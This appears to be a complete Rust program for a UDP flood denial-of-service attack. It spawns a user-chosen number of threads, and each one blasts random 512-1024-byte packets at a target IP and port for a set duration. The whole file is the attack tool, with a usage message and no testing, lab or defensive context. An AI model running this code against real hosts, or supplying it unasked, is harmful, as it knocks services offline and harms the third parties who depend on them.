use std::net::UdpSocket;
use std::time::{Duration, Instant};
use std::env;
use rand::Rng;
use std::thread;

fn worker_thread(target: String, duration: u64) {
    let socket = UdpSocket::bind("0.0.0.0:0").expect("Failed to bind socket");
    let end_time = Instant::now() + Duration::new(duration, 0);
    let mut rng = rand::thread_rng();

    let mut sent_packets = 0;

    while Instant::now() < end_time {
        // Random payload size between 512 and 1024 bytes
        let size = rng.gen_range(512..1024);
        let packet: Vec<u8> = (0..size).map(|_| rng.gen()).collect();

        match socket.send_to(&packet, &target) {
            Ok(_) => sent_packets += 1,
            Err(_) => (),
        }
    }

    println!("Thread sent {} packets to {}", sent_packets, target);
}

fn main() {
    let args: Vec<String> = env::args().collect();

    if args.len() != 5 {
        eprintln!("Usage: {} <IP> <PORT> <DURATION_SEC> <THREADS>", args[0]);
        std::process::exit(1);
    }

    let ip = &args[1];
    let port: u16 = args[2].parse().expect("Invalid port");
    let duration: u64 = args[3].parse().expect("Invalid duration");
    let threads: usize = args[4].parse().expect("Invalid thread count");

    let target = format!("{}:{}", ip, port);

    let mut handles = Vec::new();

    for _ in 0..threads {
        let target_clone = target.clone();
        handles.push(thread::spawn(move || {
            worker_thread(target_clone, duration);
        }));
    }

    for handle in handles {
        handle.join().unwrap();
    }

    println!("UDP flood complete.");
}
